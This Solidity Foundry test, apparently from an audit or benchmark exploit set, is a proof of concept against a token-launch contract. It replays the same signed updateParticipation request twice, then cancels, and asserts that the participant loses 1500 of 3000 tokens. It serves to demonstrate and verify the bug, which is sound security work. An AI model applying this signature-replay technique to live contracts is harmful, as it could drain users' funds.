// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";

contract Exploit_212_L07_r1 is ExhibitHarness {
    address internal attacker = address(0xA11CE);
    bytes32 internal userId = bytes32(uint256(0x1234));
    bytes32 internal prevId = bytes32(uint256(0x1001));
    bytes32 internal newId = bytes32(uint256(0x1002));

    function exploit() internal override {
        _victim(attacker);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        uint256 unit = 10 ** launch.tokenDecimals();
        _setupLaunchGroup();
        _fund(attacker, 3000 * unit);
        _approve(attacker, 3000 * unit);

        _participate(attacker, prevId, 1000 * unit);
        _replayUpdate(attacker, 1500 * unit);
        _cancel(attacker, newId);

        uint256 bal = currency.balanceOf(attacker);
        assertEq(bal, 1500 * unit, "attacker should lose 1500 tokens");
    }

    function _fund(address user, uint256 amount) private {
        vm.prank(admin.addr);
        currency.transfer(user, amount);
    }

    function _approve(address user, uint256 amount) private {
        vm.prank(user);
        currency.approve(address(launch), amount);
    }

    function _participate(address user, bytes32 partId, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user);
        launch.participate(req, sig);
    }

    function _replayUpdate(address user, uint256 newTokenAmount) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: user,
            tokenAmount: newTokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user);
        launch.updateParticipation(req, sig);
        launch.updateParticipation(req, sig);
        vm.stopPrank();
    }

    function _cancel(address user, bytes32 partId) private {
        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user);
        launch.cancelParticipation(req, sig);
    }
}
